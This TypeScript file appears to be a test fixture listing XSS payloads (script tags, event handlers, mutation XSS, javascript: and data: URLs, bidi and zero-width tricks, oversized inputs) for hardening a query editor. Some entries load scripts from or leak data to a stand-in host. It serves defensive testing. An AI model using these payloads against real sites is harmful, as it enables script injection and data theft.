// The XSS payload list (CLAUDE.md §11), run through every input route and every output. Our own, plus
// well-known public patterns. Invisible characters are written as \u escapes so they can be reviewed.
// No payload contains \r: CodeMirror turns \r\n into \n (inputs.spec.ts tests that on its own).

export type PayloadGroup = 'markup' | 'breakout' | 'url' | 'encoding' | 'hidden' | 'size';

export interface Payload {
  readonly name: string;
  readonly group: PayloadGroup;
  readonly text: string;
}

const ALERT_IMG = '<img src=x onerror=alert(1)>';

/** Repeats `unit` to exactly `length` characters. */
function fill(unit: string, length: number): string {
  return unit.repeat(Math.ceil(length / unit.length)).slice(0, length);
}

function group(name: PayloadGroup, entries: Record<string, string>): Payload[] {
  return Object.entries(entries).map(([key, text]) => ({ name: key, group: name, text }));
}

export const PAYLOADS: readonly Payload[] = [
  ...group('markup', {
    'script tag': '<script>alert(1)</script>',
    'script tag, mixed case and a slash': '<ScRiPt/x>alert(1)</sCrIpT>',
    'img onerror': ALERT_IMG,
    'svg onload': '<svg/onload=alert(1)>',
    'svg with a nested script': '<svg><script>alert(1)</script></svg>',
    'svg animate': '<svg><animate onbegin=alert(1) attributeName=x dur=1s>',
    'iframe srcdoc': '<iframe srcdoc="<script>parent.alert(1)</script>"></iframe>',
    'object and embed': '<object data="x"></object><embed src="x">',
    'details ontoggle': '<details open ontoggle=alert(1)>x</details>',
    'autofocus onfocus': '<input autofocus onfocus=alert(1)>',
    'mutation XSS (math/mtext/mglyph)':
      '<math><mtext><table><mglyph><style><!--</style><img title="--><img src=x onerror=alert(1)>">',
    'in real SPL': `index=web "${ALERT_IMG}" | eval x='<svg/onload=alert(1)>' | stats count by host`,
  }),
  ...group('breakout', {
    'double-quoted attribute': `">${ALERT_IMG}`,
    'single-quoted attribute': `'>${ALERT_IMG}`,
    'attribute without a tag': '" onmouseover="alert(1)" x="',
    'style attribute': `;"><style>*{color:red}</style>${ALERT_IMG}`,
    textarea: `</textarea>${ALERT_IMG}`,
    pre: `</pre>${ALERT_IMG}`,
    'span and pre': `</span></pre>${ALERT_IMG}<pre>`,
    'title and style': `</title></style>${ALERT_IMG}`,
    cdata: `]]>${ALERT_IMG}`,
    'open comment': '<!--',
    'comment breakout': `--><!-- --!>${ALERT_IMG}`,
    'markdown fence': `\`\`\`\n\n${ALERT_IMG}\n\n\`\`\`\``,
    'script string': '</script><script>alert(1)</script>',
  }),
  ...group('url', {
    // eslint-disable-next-line no-script-url -- a payload, only ever used as editor text
    'script URL': 'javascript:alert(1)',
    'script URL link': '<a href="javascript:alert(1)">x</a>',
    'script URL with a split scheme': '<a href="java&#x09;script:alert(1)">x</a>',
    'data: URL': 'data:text/html,<script>alert(1)</script>',
    'data: URL iframe': '<iframe src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">',
    'remote script': '<script src="https://egress-test.invalid/x.js"></script>',
    'css url()': 'background:url(https://egress-test.invalid/leak)',
    'css expression()': '<div style="width:expression(alert(1))">',
    'css @import': '<style>@import "https://egress-test.invalid/x.css";</style>',
    'meta refresh': '<meta http-equiv="refresh" content="0;url=https://egress-test.invalid/">',
    'base and form': '<base href="https://egress-test.invalid/"><form action=x><button>x</button>',
  }),
  ...group('encoding', {
    'named entities': '&lt;img src=x onerror=alert(1)&gt;',
    'numeric entities': '&#60;img src=x onerror=alert(1)&#62;',
    'hex entities, no semicolon': '&#x3cimg src=x onerror=alert(1)&#x3e',
    'double-encoded entities': '&amp;lt;script&amp;gt;alert(1)&amp;lt;/script&amp;gt;',
    'percent-encoded': '%3Cscript%3Ealert(1)%3C/script%3E',
    'js string escapes': '\\u003cimg src=x onerror=alert(1)\\u003e',
    'template literal': '${alert(1)}',
    'template engines': '{{constructor.constructor("alert(1)")()}}',
    'backtick macro': '`${alert(1)}` `<img src=x onerror=alert(1)>`',
    'inline comment': '```</pre><script>alert(1)</script>```',
    'dashboard token': '$<img src=x onerror=alert(1)>$ $form.x|h$',
    'prototype keys': '{"__proto__":{"x":1},"constructor":{"prototype":{"x":1}}}',
  }),
  ...group('hidden', {
    'bidi override': 'index=web user="‮nimda‬" | where x=1',
    'bidi isolates': 'a⁦b⁧c⁨d⁩e',
    'zero-width': '<scr​ipt>a‌l‍e﻿rt(1)</script>',
    'look-alikes': 'a ｜ stats ［x］ “q” ‘s’ b c',
    'hidden characters inside markup': '<img src=x ‮onerror​=alert(1)>',
    'null byte': '<scr\u0000ipt>alert(1)</scr\u0000ipt>',
    'full-width angle brackets': '＜script＞alert(1)＜/script＞',
  }),
  ...group('size', {
    '60 nested brackets': `${'['.repeat(60)}${ALERT_IMG}${']'.repeat(60)}`,
    '10,000 nested brackets': `${'['.repeat(10_000)}${ALERT_IMG}${']'.repeat(10_000)}`,
    '10,000 unclosed brackets': `${'[('.repeat(5_000)}${ALERT_IMG}`,
    // Exactly the editor's cap (packages/web/src/limits.ts).
    '1 MB of markup': fill(`index=web "${ALERT_IMG}" | eval x="</pre>"\n`, 1_000_000),
  }),
];

export const PAYLOAD_GROUPS: readonly PayloadGroup[] = [
  'markup',
  'breakout',
  'url',
  'encoding',
  'hidden',
  'size',
];

/** A share link holds at most 100 KB (packages/web/src/share.ts). */
export const fitsInLink = (p: Payload): boolean => p.text.length < 100_000;
/** A person can't type a null byte, and real key presses are too slow for the long ones. */
export const typeable = (p: Payload): boolean => p.text.length < 500 && !p.text.includes('\0');
